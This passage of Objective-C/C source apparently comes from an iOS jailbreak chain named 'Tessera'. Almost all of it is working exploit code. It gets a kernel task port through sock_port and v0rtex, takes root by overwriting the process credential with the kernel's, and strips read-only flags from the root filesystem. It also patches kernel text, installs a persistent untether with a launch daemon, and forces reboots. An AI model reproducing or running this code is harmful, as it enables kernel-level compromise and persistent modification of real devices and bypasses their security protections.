    NSLog(@"TESSERA-SPMOUNT mount=%d errno=%d mflag=0x%08x mkern=0x%08x",
          r, e, (unsigned)mf2, (unsigned)mk2);
    if (mdata) { kvread32(tp, mdata, &hf); kvread32(tp, mdata + 0xb8, &atrb); }
    NSLog(@"TESSERA-SPMOUNT post hfs_flags=0x%08x vcbAtrb=0x%08x", (unsigned)hf, (unsigned)atrb);
    if (mp) { kvwrite32(tp, mp + 0x38, mf); kvwrite32(tp, mp + 0x3c, mk); }
    probe_path("sp-write-usr", "/usr/.tessera-w", O_CREAT | O_WRONLY | O_TRUNC, 0644);
    return 0x71;
}

/* Credential walk only (sock_port), no mount writes */
__attribute__((visibility("default")))
int tessera_spcreds(void)
{
    kptr_t kb = 0;
    mach_port_t tp = sock_port_get_tfp0(&kb);
    NSLog(@"TESSERA-SPCREDS tfp0=0x%x kbase=0x%x uid=%d pid=%d",
          (unsigned)tp, (unsigned)kb, getuid(), getpid());
    if (tp == MACH_PORT_NULL) return 0x80;
    init_kernel_memory(tp);
    uint32_t ktask = 0, mytask = 0, myproc = 0, kproc = 0, kcred = 0;
    kvread32(tp, kva_of(kb, 0x80456030u), &ktask);
    NSLog(@"TESSERA-SPCREDS kernel_task=0x%x", (unsigned)ktask);
    uint32_t t = ktask;
    int mypid = getpid();
    for (int i = 0; i < 2000 && t; i++) {
        uint32_t next = 0, bsd = 0, pid = 0;
        if (kvread32(tp, t + 0x18, &next) != 0) break;
        if (kvread32(tp, t + 0x22c, &bsd) == 0 && bsd &&
            kvread32(tp, bsd + 0x8, &pid) == 0 && pid == (uint32_t)mypid) {
            mytask = t; myproc = bsd;
            NSLog(@"TESSERA-SPCREDS found at iter=%d task=0x%x proc=0x%x", i, (unsigned)t, (unsigned)bsd);
            break;
        }
        t = next;
        if (t == ktask) break;
    }
    if (ktask) kvread32(tp, ktask + 0x22c, &kproc);
    if (kproc) kvread32(tp, kproc + 0x98, &kcred);
    NSLog(@"TESSERA-SPCREDS prog ktask=0x%x kproc=0x%x kcred=0x%x mytask=0x%x myproc=0x%x",
          (unsigned)ktask, (unsigned)kproc, (unsigned)kcred, (unsigned)mytask, (unsigned)myproc);
    if (mytask && myproc && kcred) {
        kvwrite32(tp, myproc + 0x98, kcred);
        setuid(0); setgid(0);
        NSLog(@"TESSERA-SPCREDS after uid=%d euid=%d", getuid(), geteuid());
    } else {
        NSLog(@"TESSERA-SPCREDS skip write (no validated proc)");
    }
    return 0x81;
}

/* Rootfs via data only: creds, find hfsmount, clear ro flags, probe write */
__attribute__((visibility("default")))
int tessera_sphfs(void)
{
    kptr_t kb = 0;
    mach_port_t tp = sock_port_get_tfp0(&kb);
    if (tp == MACH_PORT_NULL) { NSLog(@"TESSERA-SPHFS no tfp0"); return 0x90; }
    init_kernel_memory(tp);
    uint32_t ktask = 0, mytask = 0, myproc = 0, kproc = 0, kcred = 0;
    kvread32(tp, kva_of(kb, 0x80456030u), &ktask);
    uint32_t t = ktask; int mypid = getpid();
    for (int i = 0; i < 2000 && t; i++) {
        uint32_t next = 0, bsd = 0, pid = 0;
        if (kvread32(tp, t + 0x18, &next) != 0) break;
        if (kvread32(tp, t + 0x22c, &bsd) == 0 && bsd &&
            kvread32(tp, bsd + 0x8, &pid) == 0 && pid == (uint32_t)mypid) { mytask = t; myproc = bsd; break; }
        t = next; if (t == ktask) break;
    }
    if (ktask) kvread32(tp, ktask + 0x22c, &kproc);
    if (kproc) kvread32(tp, kproc + 0x98, &kcred);
    if (myproc && kcred) { kvwrite32(tp, myproc + 0x98, kcred); setuid(0); setgid(0); }
    g_tfp0 = tp; g_my_ucred = kcred; g_kernproc = kproc;
    NSLog(@"TESSERA-SPHFS uid=%d pid=%d proc=0x%x", getuid(), mypid, (unsigned)myproc);

    uint32_t vn = 0, mp = 0, mf = 0, mk = 0;
    kvread32(tp, kva_of(kb, 0x80456138u), &vn);
    if (vn) kvread32(tp, vn + 0x84, &mp);
    if (mp) { kvread32(tp, mp + 0x38, &mf); kvread32(tp, mp + 0x3c, &mk); }
    NSLog(@"TESSERA-SPHFS mp=0x%x mflag=0x%08x mkern=0x%08x", (unsigned)mp, (unsigned)mf, (unsigned)mk);

    /* find mnt_data: a heap pointer in the mount struct that points back to mp */
    uint32_t hfs = 0, hoff = 0, backoff = 0;
    for (uint32_t off = 0x40; off < 0x400 && mp && !hfs; off += 4) {
        uint32_t p = 0;
        if (kvread32(tp, mp + off, &p) != 0 || p < 0x80000000u || p > 0xf0000000u) continue;
        for (uint32_t q = 0; q < 0x100; q += 4) {
            uint32_t w = 0;
            if (kvread32(tp, p + q, &w) == 0 && w == mp) { hfs = p; hoff = off; backoff = q; break; }
        }
    }
    uint32_t hf = 0, atrb = 0;
    if (hfs) { kvread32(tp, hfs, &hf); kvread32(tp, hfs + 0xb8, &atrb); }
    NSLog(@"TESSERA-SPHFS hfs=0x%x off=0x%x back=0x%x hfs_flags=0x%08x vcbAtrb=0x%08x",
          (unsigned)hfs, (unsigned)hoff, (unsigned)backoff, (unsigned)hf, (unsigned)atrb);

    if (mp) { kvwrite32(tp, mp + 0x38, mf & ~1u); kvwrite32(tp, mp + 0x3c, mk & ~0x08000000u); }
    if (hfs) kvwrite32(tp, hfs, hf & ~1u);          /* clear HFS_READ_ONLY */
    uint32_t mf2 = 0;
    if (mp) kvread32(tp, mp + 0x38, &mf2);
    NSLog(@"TESSERA-SPHFS after mflag=0x%08x", (unsigned)mf2);
    probe_path("sphfs-write", "/usr/.tessera-w", O_CREAT | O_WRONLY | O_TRUNC, 0644);
    return 0x91;
}

/* Stock stage 1 on sock_port: root -> rootfs writable (mount data flags)
   -> extract procyon -> reboot.  No v0rtex, no mount(2). */
__attribute__((visibility("default")))
int tessera_stage1(unsigned char *data, unsigned len)
{
    g_data = data; g_len = len;
    kptr_t kb = 0;
    mach_port_t tp = sock_port_get_tfp0(&kb);
    NSLog(@"TESSERA-STAGE1 start tfp0=0x%x kbase=0x%x len=%u", (unsigned)tp, (unsigned)kb, len);
    if (tp == MACH_PORT_NULL) return -1;
    init_kernel_memory(tp);

    uint32_t ktask = 0, mytask = 0, myproc = 0, kproc = 0, kcred = 0;
    kvread32(tp, kva_of(kb, 0x80456030u), &ktask);
    uint32_t t = ktask; int mypid = getpid();
    for (int i = 0; i < 2000 && t; i++) {
        uint32_t next = 0, bsd = 0, pid = 0;
        if (kvread32(tp, t + 0x18, &next) != 0) break;
        if (kvread32(tp, t + 0x22c, &bsd) == 0 && bsd &&
            kvread32(tp, bsd + 0x8, &pid) == 0 && pid == (uint32_t)mypid) { mytask = t; myproc = bsd; break; }
        t = next; if (t == ktask) break;
    }
    if (ktask) kvread32(tp, ktask + 0x22c, &kproc);
    if (kproc) kvread32(tp, kproc + 0x98, &kcred);
    if (myproc && kcred) { kvwrite32(tp, myproc + 0x98, kcred); setuid(0); setgid(0); }
    NSLog(@"TESSERA-STAGE1 uid=%d euid=%d proc=0x%x", getuid(), geteuid(), (unsigned)myproc);

    uint32_t vn = 0, mp = 0, mf = 0, mk = 0;
    kvread32(tp, kva_of(kb, 0x80456138u), &vn);
    if (vn) kvread32(tp, vn + 0x84, &mp);
    if (mp) { kvread32(tp, mp + 0x38, &mf); kvread32(tp, mp + 0x3c, &mk); }
    if (mp) { kvwrite32(tp, mp + 0x38, mf & ~1u); kvwrite32(tp, mp + 0x3c, mk & ~0x08000000u); }
    NSLog(@"TESSERA-STAGE1 mount mp=0x%x mf=0x%08x -> writable", (unsigned)mp, (unsigned)mf);

    errno = 0;
    int wfd = open("/usr/.tessera-w", O_CREAT | O_WRONLY | O_TRUNC, 0644);
    int werr = errno;
    if (wfd >= 0) { close(wfd); unlink("/usr/.tessera-w"); }
    NSLog(@"TESSERA-STAGE1 rootfs-write fd=%d errno=%d", wfd, werr);
    if (wfd < 0) { NSLog(@"TESSERA-STAGE1-SKIP rootfs read-only"); return -2; }

    const char *tmp = getenv("TMPDIR");
    if (!tmp) tmp = "/tmp/";
    char dir[512];
    snprintf(dir, sizeof dir, "%stessera", tmp);
    mkdir(dir, 0755);

    if (!g_data || g_len < 8) { NSLog(@"TESSERA-STAGE1 no payload"); return -3; }

    char procyon_path[640] = {0};
    size_t off = 0;
    while (off + 4 <= g_len) {
        uint32_t nl = le32(g_data + off); off += 4;
        if (off + nl + 4 > g_len || nl == 0 || nl > 200) break;
        char name[201]; memcpy(name, g_data + off, nl); name[nl] = 0; off += nl;
        uint32_t dl = le32(g_data + off); off += 4;
        if (off + dl > g_len) break;
        const unsigned char *body = g_data + off; off += dl;
        const char *sha = sha_for(name, nl);
        if (!sha || !sha256_ok(body, dl, sha)) { NSLog(@"TESSERA-STAGE1 skip %s", name); continue; }
        if (strcmp(name, PROCYON_NAME) == 0) {
            snprintf(procyon_path, sizeof procyon_path, "%s/%s", dir, name);
            NSLog(@"TESSERA-STAGE1 tar n=%u r=%d", dl, write_all(procyon_path, body, dl));
        }
    }
    if (!procyon_path[0]) { NSLog(@"TESSERA-STAGE1 no procyon tar"); return -4; }

    int er = extract_tgz(procyon_path, "/");
    NSLog(@"TESSERA-STAGE1 extract rc=%d errs=%d stage3=%d loader=%d",
          er, g_untar_errors, access("/var/root/procyon/stage3.bin", F_OK),
          access("/usr/libexec/wifiFirmwareLoaderLegacy", F_OK));
    if (access("/var/root/procyon/stage3.bin", F_OK) != 0) {
        NSLog(@"TESSERA-STAGE1-FAIL untether missing; rebooting anyway");
        sync();
        sleep(2);
        reboot(0);
        while (1) sleep(1);
        return -5;
    }
    NSLog(@"TESSERA-STAGE1-REBOOT untether staged");
    sync();
    sleep(2);
    reboot(0);
    while (1) sleep(1);
    return 0;
}


/* ---- Tessera phased install --------------------------------------------
   Phase 1 (rootfs half survives?): extract everything except procyon's
   SpringBoard-disable plist.  Nothing here can take the UI down, so the
   next boot either shows the untether working (loader symlink is live) or
   a normal phone.
   Phase 2: the rootfs half is still present after a boot, so arm the
   untether (plist) and drop a rescue daemon that brings SpringBoard back
   if the boot chain does not finish.                                        */

static void tf_put(int fd, const char *p, size_t n)
{
    size_t off = 0;
    while (off < n) { ssize_t w = write(fd, p + off, n - off); if (w <= 0) break; off += (size_t)w; }
}

static void tf_write(char *path, const char *body, int len, int mode)
{
    int fd = open(path, O_CREAT | O_WRONLY | O_TRUNC, mode);
    if (fd < 0) { NSLog(@"TESSERA-WRITE open %s: %d", path, errno); return; }
    tf_put(fd, body, (size_t)len);
    if (fsync(fd) != 0) NSLog(@"TESSERA-WRITE fsync %s: %d", path, errno);
    fchmod(fd, mode);
    close(fd);
    NSLog(@"TESSERA-WRITE %s len=%d", path, len);
}

static void tf_mlog(const char *line)
{
    int fd = open("/var/mobile/Media/tessera.log", O_CREAT | O_WRONLY | O_APPEND, 0644);
    if (fd < 0) return;
    tf_put(fd, line, strlen(line));
    tf_put(fd, "\n", 1);
    fsync(fd);
    close(fd);
}

static mach_port_t tf_root(uint32_t *kb_out, uint32_t *mp_out)
{
    kptr_t kb = 0;
    mach_port_t tp = sock_port_get_tfp0(&kb);
    if (tp == MACH_PORT_NULL) return MACH_PORT_NULL;
    init_kernel_memory(tp);
    uint32_t ktask = 0, mytask = 0, myproc = 0, kproc = 0, kcred = 0;
    kvread32(tp, kva_of(kb, 0x80456030u), &ktask);
    uint32_t t = ktask; int mypid = getpid();
    for (int i = 0; i < 2000 && t; i++) {
        uint32_t next = 0, bsd = 0, pid = 0;
        if (kvread32(tp, t + 0x18, &next) != 0) break;
        if (kvread32(tp, t + 0x22c, &bsd) == 0 && bsd &&
            kvread32(tp, bsd + 0x8, &pid) == 0 && pid == (uint32_t)mypid) { mytask = t; myproc = bsd; break; }
        t = next; if (t == ktask) break;
    }
    if (ktask) kvread32(tp, ktask + 0x22c, &kproc);
    if (kproc) kvread32(tp, kproc + 0x98, &kcred);
    if (myproc && kcred) { kvwrite32(tp, myproc + 0x98, kcred); setuid(0); setgid(0); }
    g_tfp0 = tp; g_my_ucred = kcred; g_kernproc = kproc;
    uint32_t vn = 0, mp = 0, mf = 0, mk = 0;
    kvread32(tp, kva_of(kb, 0x80456138u), &vn);
    if (vn) kvread32(tp, vn + 0x84, &mp);
    if (mp) { kvread32(tp, mp + 0x38, &mf); kvread32(tp, mp + 0x3c, &mk); }
    if (mp) { kvwrite32(tp, mp + 0x38, mf & ~1u); kvwrite32(tp, mp + 0x3c, mk & ~0x08000000u); }
    if (kb_out) *kb_out = (uint32_t)kb;
    if (mp_out) *mp_out = mp;
    return tp;
}

static const char *tf_rescue_sh =
"#!/bin/sh\n"
"exec >>/var/mobile/Media/tessera-boot.log 2>&1\n"
"echo \"=== tessera rescue boot\"\n"
"/bin/date\n"
"/bin/ls -l /usr/libexec/wifiFirmwareLoaderLegacy /usr/sbin/racoon /etc/racoon/racoon.conf /etc/racoon/stage2 /var/root/procyon/stage3.bin /usr/bin/procyon\n"
"/bin/cat /var/db/com.apple.xpc.launchd/disabled.plist\n"
"/bin/launchctl list | /usr/bin/grep -iE 'racoon|firmware|SpringBoard|backboard'\n"
"/bin/sleep 20\n"
"/bin/launchctl enable system/com.apple.backboardd\n"
"/bin/launchctl enable system/com.apple.SpringBoard\n"
"/bin/launchctl start system/com.apple.backboardd\n"
"/bin/launchctl start system/com.apple.SpringBoard\n"
"echo \"=== tessera rescue done\"\n";

static const char *tf_rescue_plist =
"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
"<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
"<plist version=\"1.0\">\n<dict>\n"
"<key>Label</key><string>com.tessera.rescue</string>\n"
"<key>ProgramArguments</key><array><string>/bin/sh</string><string>/var/root/tessera-rescue.sh</string></array>\n"
"<key>RunAtLoad</key><true/>\n"
"<key>KeepAlive</key><false/>\n"
"</dict>\n</plist>\n";

__attribute__((visibility("default")))
int tessera_run(unsigned char *data, unsigned len)
{
    g_data = data; g_len = len;
    uint32_t kb = 0, mp = 0;
    mach_port_t tp = tf_root(&kb, &mp);
    tf_mlog("root-done");
    NSLog(@"TESSERA-RUN start tfp0=0x%x kbase=0x%x len=%u uid=%d", (unsigned)tp, kb, len, getuid());
    if (tp == MACH_PORT_NULL) { NSLog(@"TESSERA-RUN no tfp0"); return -1; }

    uint32_t enf = 0xffffffffu, mf2 = 0;
    kvread32(tp, kva_of(kb, 0x803fe20cu), &enf);
    if (mp) kvread32(tp, mp + 0x38, &mf2);

    char tgt[256]; tgt[0] = 0;
    ssize_t rl = readlink("/usr/libexec/wifiFirmwareLoaderLegacy", tgt, sizeof tgt - 1);
    if (rl > 0) tgt[rl] = 0;
    int have = (access("/usr/bin/procyon", F_OK) == 0 &&
                access("/var/root/procyon/stage3.bin", F_OK) == 0);
    int loader_ok = (rl > 0 && strcmp(tgt, "/usr/sbin/racoon") == 0);
    NSLog(@"TESSERA-RUN enforce=0x%x mflag=0x%08x procyon=%d loader=%d ->%s uid=%d",
          (unsigned)enf, (unsigned)mf2, have, loader_ok, tgt, getuid());
    char line[320];
    snprintf(line, sizeof line, "run enforce=0x%x mflag=0x%08x procyon=%d loader=%d mark=%d ->%s",
             (unsigned)enf, (unsigned)mf2, have, loader_ok, access("/usr/.tessera-persist", F_OK), tgt);
    tf_mlog(line);

    if (!g_data || g_len < 8) { NSLog(@"TESSERA-RUN no payload"); return -3; }

    const char *tmp = getenv("TMPDIR");
    if (!tmp) tmp = "/tmp/";
    char dir[512];
    snprintf(dir, sizeof dir, "%stessera", tmp);
    mkdir(dir, 0755);
    char procyon_path[640] = {0};
    size_t off = 0;
    while (off + 4 <= g_len) {
        uint32_t nl = le32(g_data + off); off += 4;
        if (off + nl + 4 > g_len || nl == 0 || nl > 200) break;
        char name[201]; memcpy(name, g_data + off, nl); name[nl] = 0; off += nl;
        uint32_t dl = le32(g_data + off); off += 4;
        if (off + dl > g_len) break;
        const unsigned char *body = g_data + off; off += dl;
        const char *sha = sha_for(name, nl);
        if (!sha || !sha256_ok(body, dl, sha)) { NSLog(@"TESSERA-RUN skip %s", name); continue; }
        if (strcmp(name, PROCYON_NAME) == 0) {
            snprintf(procyon_path, sizeof procyon_path, "%s/%s", dir, name);
            NSLog(@"TESSERA-RUN tar n=%u r=%d", dl, write_all(procyon_path, body, dl));
        }
    }
    if (!procyon_path[0]) {
        NSLog(@"TESSERA-RUN no procyon tar");
        tf_mlog("no payload; reboot");
        sync(); sleep(2); reboot(0);
        while (1) sleep(1);
        return -4;
    }

    if (enf == 0 && have) {
        NSLog(@"TESSERA-RUN UNTETHER-ACTIVE (enforce=0)");
        tf_mlog("untether active: enforce=0");
        sync(); sleep(2); reboot(0);
        while (1) sleep(1);
        return 0;
    }



    /* Physical map (ported from procyon stage3): optional, used for the
       kernel-text mount patch when it initialises. */
    int pr = phys_init(g_my_ucred, g_kernproc, kb);
    NSLog(@"TESSERA-RUN phys=%d", pr);
    {
        char pl[200];
        snprintf(pl, sizeof pl, "phys=%d mbase=0x%x ttep=0x%x", pr,
                 (unsigned)phys_mbase(), (unsigned)phys_ttep());
        tf_mlog(pl);
    }
    if (pr == 0) {
        uint32_t before = 0, after = 0;
        kvread32(tp, kb + 0x1020e2u, &before);
        {
            char pl2[96];
            snprintf(pl2, sizeof pl2, "patch: va=0x%x before=0x%08x pa=0x%x",
                     kb + 0x1020e2u, before, kvtophys(kb + 0x1020e2u));
            tf_mlog(pl2);
        }
        int mp1 = ktext_byte(kb + 0x1020e2 + 1, 0xe0);
        tf_mlog(mp1 == 0 ? "patch: write ok" : "patch: write failed");
        after = phys_read32(kvtophys(kb + 0x1020e2u));   /* uncached view */
        { char vv[96]; snprintf(vv, sizeof vv, "patch: phys-readback=0x%08x", after); tf_mlog(vv); }
        NSLog(@"TESSERA-RUN mountpatch=%d 0x%08x -> 0x%08x", mp1, before, after);
        char ml[96];
        snprintf(ml, sizeof ml, "mountpatch %d 0x%08x->0x%08x", mp1, before, after);
        tf_mlog(ml);
    }

    /* No mount(2) call at all: HFS's update path reads `data` as a struct and
       is fragile, and the gate that actually blocks writes is not the VFS flag
       but HFS's own HFS_READ_ONLY.  struct mount.mnt_data is at 0x8b8
       (mnt_vfsstat is 0x868 bytes and sits after mnt_maxsymlinklen at 0x48),
       and struct hfsmount starts with hfs_flags; bit 0 is HFS_READ_ONLY. */
    {
        uint32_t mf0 = 0;
        if (mp) kvread32(tp, mp + 0x38, &mf0);
        if (mp) kvwrite32(tp, mp + 0x38, mf0 & ~1u);          /* ~MNT_RDONLY */
        { char l0[96]; snprintf(l0, sizeof l0, "mnt_flag 0x%08x -> rw", (unsigned)mf0); tf_mlog(l0); }

        uint32_t hfsmp = 0;
        uint32_t cand = 0;
        if (mp) kvread32(tp, mp + 0x8b4, &cand);   /* struct mount.mnt_data */
        if (cand >= 0x80000000u) {
            uint32_t hmp = 0;
            kvread32(tp, cand + 0x30, &hmp);       /* hfsmount.hfs_mp */
            if (hmp != mp) {
                char lb[96];
                snprintf(lb, sizeof lb, "mnt_data=0x%x hfs_mp=0x%x mismatch", cand, hmp);
                tf_mlog(lb);
                cand = 0;
            }
        }
        for (uint32_t off = 0x700; off <= 0xa00 && mp && !cand; off += 4) {
            uint32_t p = 0;
            if (kvread32(tp, mp + off, &p) != 0 || p < 0x80000000u) continue;
            uint32_t blk = 0, fl = 0, cnt = 0;
            if (kvread32(tp, p, &fl) != 0) continue;
            kvread32(tp, p + 4, &blk);
            kvread32(tp, p + 8, &cnt);
            if ((blk == 0x200 || blk == 0x400 || blk == 0x800 || blk == 0x1000) && cnt > 1000) {
                hfsmp = p;
                { char l1[128]; snprintf(l1, sizeof l1, "hfsmp@0x%x=0x%x flags=0x%x", off, p, fl); tf_mlog(l1); }
                break;
            }
        }
        if (!hfsmp && cand >= 0x80000000u) {
            uint32_t blk = 0, cnt = 0;
            kvread32(tp, cand + 4, &blk);
            kvread32(tp, cand + 8, &cnt);
            { char l2[128]; snprintf(l2, sizeof l2, "mnt_data=0x%x blk=0x%x cnt=%u", cand, blk, cnt); tf_mlog(l2); }
            if ((blk == 0x200 || blk == 0x400 || blk == 0x800 || blk == 0x1000)) hfsmp = cand;
        }
        if (hfsmp) {
            uint32_t fl = 0;
            kvread32(tp, hfsmp, &fl);
            { char l3[96]; snprintf(l3, sizeof l3, "hfs_flags=0x%x", fl); tf_mlog(l3); }
            if (fl & 1u) {
                kvwrite32(tp, hfsmp, fl & ~1u);
                uint32_t nf = 0;
                kvread32(tp, hfsmp, &nf);
                { char l4[96]; snprintf(l4, sizeof l4, "hfs: HFS_READ_ONLY cleared -> 0x%x", nf); tf_mlog(l4); }
            }
        } else {
            tf_mlog("hfs: hfsmount not found");
        }
    }

    /* write a marker and flush it, so the next boot can prove persistence */
    tf_write("/usr/.tessera-persist", "tessera\n", 8, 0644);

    /* phase 1 first: write the file set into the buffer cache (cheap), then
       remount the rootfs rw and sync so the dirty pages are journalled to
       the volume.  Doing 6.5 MB of HFS writes on a freshly remounted root
       is what killed the process last time. */
    g_untar_skip_danger = 1;
    int er = extract_tgz(procyon_path, "/");
    g_untar_skip_danger = 0;
    int st3 = access("/var/root/procyon/stage3.bin", F_OK);
    char t2[256]; t2[0] = 0;
    ssize_t rl2 = readlink("/usr/libexec/wifiFirmwareLoaderLegacy", t2, sizeof t2 - 1);
    if (rl2 > 0) t2[rl2] = 0;
    NSLog(@"TESSERA-RUN phase1 extract rc=%d errs=%d fsync=%d stage3=%d loader->%s",
          er, g_untar_errors, g_untar_fsync_errors, st3, t2);
    snprintf(line, sizeof line, "phase1 rc=%d errs=%d fsync=%d stage3=%d loader->%s",
             er, g_untar_errors, g_untar_fsync_errors, st3, t2);
    tf_mlog(line);
    tf_write("/var/root/.tessera-phase1", "1\n", 2, 0644);

    sync(); sleep(3); reboot(0);
    while (1) sleep(1);
    return 0;
}

/* Safe extraction diagnostic: skip ./var, log each failure, clean reboot */
__attribute__((visibility("default")))
int tessera_exdiag(unsigned char *data, unsigned len)
{
    g_untar_skip_danger = 1;   /* everything except the SpringBoard-disable plist */
    NSLog(@"TESSERA-EXDIAG start (skip only disabled.plist)");
    return tessera_stage1(data, len);
}


/* Read-only verify: did the untether install and take over? */
__attribute__((visibility("default")))
int tessera_verify(void)
{
    tf_mlog("verify-enter");
    kptr_t kb = 0;
    mach_port_t tp = sock_port_get_tfp0(&kb);
    tf_mlog("verify-tfp0");
    if (tp == MACH_PORT_NULL) { NSLog(@"TESSERA-VERIFY no tfp0"); tf_mlog("verify-no-tfp0"); return 0xA0; }
    init_kernel_memory(tp);
    uint32_t ktask = 0, mytask = 0, myproc = 0, kproc = 0, kcred = 0;
    kvread32(tp, kva_of(kb, 0x80456030u), &ktask);
    uint32_t t = ktask; int mypid = getpid();
    for (int i = 0; i < 2000 && t; i++) {
        uint32_t next = 0, bsd = 0, pid = 0;
        if (kvread32(tp, t + 0x18, &next) != 0) break;
        if (kvread32(tp, t + 0x22c, &bsd) == 0 && bsd &&
            kvread32(tp, bsd + 0x8, &pid) == 0 && pid == (uint32_t)mypid) { mytask = t; myproc = bsd; break; }
        t = next; if (t == ktask) break;
    }
    if (ktask) kvread32(tp, ktask + 0x22c, &kproc);
    if (kproc) kvread32(tp, kproc + 0x98, &kcred);
    if (myproc && kcred) { kvwrite32(tp, myproc + 0x98, kcred); setuid(0); setgid(0); }

    uint32_t enf = 0xffffffffu, vn = 0, mp = 0, mf = 0;
    kvread32(tp, kva_of(kb, 0x803fe20cu), &enf);
    kvread32(tp, kva_of(kb, 0x80456138u), &vn);
    if (vn) kvread32(tp, vn + 0x84, &mp);
    if (mp) kvread32(tp, mp + 0x38, &mf);
    char tgt[256]; tgt[0] = 0;
    ssize_t rl = readlink("/usr/libexec/wifiFirmwareLoaderLegacy", tgt, sizeof tgt - 1);
    if (rl > 0) tgt[rl] = 0;
    NSLog(@"TESSERA-VERIFY enforce=0x%x mp=0x%x mflag=0x%08x stage3=%d loader=%d ->%s dpkg=%d breakfast=%d",
          (unsigned)enf, (unsigned)mp, (unsigned)mf,
          access("/var/root/procyon/stage3.bin", F_OK),
          access("/usr/libexec/wifiFirmwareLoaderLegacy", F_OK), tgt,
          access("/usr/bin/dpkg", X_OK),
          access("/Applications/Breakfast.app/Breakfast", X_OK));
    sync(); sleep(2); reboot(0);
    while (1) sleep(1);
    return 0xA1;
}


/* sock_port feasibility: WebContent must be able to create an AF_INET6
   socket and set its IPv6 options.  No kernel exploit here. */
__attribute__((visibility("default")))
int tessera_socktest(void)
{
    errno = 0;
    int s = socket(AF_INET6, SOCK_STREAM, IPPROTO_TCP);
    int e1 = errno;
    NSLog(@"TESSERA-SOCKTEST socket=%d errno=%d", s, e1);
    if (s < 0) return 0x50;
    struct so_np_extensions sonpx;
    sonpx.npx_flags = SONPX_SETOPTSHUT;
    sonpx.npx_mask = SONPX_SETOPTSHUT;
    errno = 0;
    int r2 = setsockopt(s, SOL_SOCKET, SO_NP_EXTENSIONS, &sonpx, sizeof sonpx);
    int e2 = errno;
    int minmtu = -1;
    errno = 0;
    int r3 = setsockopt(s, IPPROTO_IPV6, 42 /* IPV6_USE_MIN_MTU */, &minmtu, sizeof minmtu);
    int e3 = errno;
    errno = 0;
    int r4 = disconnectx(s, 0, 0);
    int e4 = errno;
    NSLog(@"TESSERA-SOCKTEST np=%d/%d mtu=%d/%d disc=%d/%d", r2, e2, r3, e3, r4, e4);
    close(s);
    return 0x51;
}

__attribute__((visibility("default")))
int run_v0rtex_payload(unsigned char *data, unsigned len)
{
    g_data = data;
    g_len = len;
    offsets_t *off = get_offsets();
    if (!off) { NSLog(@"V0RTEX-NOOFF"); return -1; }
    NSLog(@"V0RTEX-START base=0x%x payload=%u ver=%s", (unsigned)off->base, len, off->version);
    NSLog(@"V0RTEX enter kbase=0x%x", (unsigned)off->base);
    kern_return_t kr = KERN_FAILURE;
    for (int attempt = 1; attempt <= 5; attempt++) {
        NSLog(@"V0RTEX attempt %d", attempt);
        kr = v0rtex(off, v0_cb, NULL);
        NSLog(@"V0RTEX attempt %d kr=%d", attempt, (int)kr);
        if (kr == KERN_SUCCESS) break;
        usleep(200000);
    }
    NSLog(@"V0RTEX-DONE kr=%d", (int)kr);
    return (int)kr;
}

/* Mapper self-test: exercises the relocated image, its binds and file I/O
   without touching the kernel.  Writes a marker in TMPDIR so the host can
   confirm the mapped dylib really ran. */
__attribute__((visibility("default")))
int tessera_map_test(void)
{
    const char *tmp = getenv("TMPDIR");
    if (!tmp) tmp = "/tmp/";
    char path[512];
    snprintf(path, sizeof path, "%stessera-map.log", tmp);
    char line[160];
    int n = snprintf(line, sizeof line, "MAP-ENTRY ok uid=%d euid=%d tmpdir=%s\n",
                     getuid(), geteuid(), tmp);
    int fd = open(path, O_CREAT | O_WRONLY | O_APPEND, 0644);
    if (fd >= 0) { (void)!write(fd, line, (size_t)n); close(fd); }
    NSLog(@"TESSERA-MAP-ENTRY ok uid=%d euid=%d n=%d fd=%d", getuid(), geteuid(), n, fd);
    return 0x5E55E4A;
}

/* Remount diagnostics, run through the JIT mapper. */
__attribute__((visibility("default")))
int tessera_remount_test(void)
{
    struct statfs fs;
    int r1 = statfs("/", &fs);
    int e1 = errno;
    NSLog(@"RM statfs r=%d errno=%d flags=0x%x type=%s dir=%s",
          r1, e1, fs.f_flags, fs.f_fstypename, fs.f_mntonname);

    struct statfs a;
    memcpy(&a, &fs, sizeof a);
    a.f_flags &= ~MNT_RDONLY;
    errno = 0;
    int r2 = mount(a.f_fstypename, a.f_mntonname, MNT_UPDATE, &a);
    int e2 = errno;
    NSLog(@"RM mount(type,dir) r=%d errno=%d", r2, e2);

    errno = 0;
    int r3 = mount("hfs", "/", MNT_UPDATE, &a);
    int e3 = errno;
    NSLog(@"RM mount(hfs,/) r=%d errno=%d", r3, e3);

    struct statfs b;
    if (statfs("/", &b) == 0)
        NSLog(@"RM after flags=0x%x ro=%d", b.f_flags, !!(b.f_flags & MNT_RDONLY));
    return 0x524d;
}

/* ---- Stage 2: the untether has patched AMFI, so unsigned exec works.
   Download the bootstrap natively, install it with dpkg, point APT at the
   Breakfast repo. ------------------------------------------------------- */

static int tf_download(const char *url, const char *path)
{
    @autoreleasepool {
        NSURL *u = [NSURL URLWithString:[NSString stringWithUTF8String:url]];
        if (!u) return -1;
        NSData *d = [NSData dataWithContentsOfURL:u];
        if (!d || d.length < 16) return -2;
        int fd = open(path, O_CREAT | O_WRONLY | O_TRUNC, 0644);
        if (fd < 0) return -3;
        const char *b = (const char *)d.bytes;
        size_t n = d.length, off = 0;
        while (off < n) { ssize_t w = write(fd, b + off, n - off); if (w <= 0) break; off += (size_t)w; }
        fsync(fd);
        close(fd);
        return (int)d.length;
    }
}

__attribute__((visibility("default")))
int tessera_finish(unsigned char *data, unsigned len)
{
    g_data = data; g_len = len;
    uint32_t kb = 0, mp = 0;
    mach_port_t tp = tf_root(&kb, &mp);
    if (tp == MACH_PORT_NULL) { return -1; }
    tf_mlog("finish-enter");

    uint32_t enf = 0xffffffffu;
    kvread32(tp, kva_of(kb, 0x803fe20cu), &enf);
    char l[260];
    char lt[256]; lt[0] = 0;
    ssize_t lr = readlink("/usr/libexec/wifiFirmwareLoaderLegacy", lt, sizeof lt - 1);
    if (lr > 0) lt[lr] = 0;
    snprintf(l, sizeof l, "finish enforce=0x%x procyon=%d loader->%s stage3=%d dpkg=%d breakfast=%d",
             (unsigned)enf, access("/usr/bin/procyon", F_OK), lt,
             access("/var/root/procyon/stage3.bin", F_OK),
             access("/usr/bin/dpkg", X_OK),
             access("/Applications/Breakfast.app/Breakfast", X_OK));
    NSLog(@"TESSERA-FINISH %s", l);
    tf_mlog(l);

    if (enf != 0) {
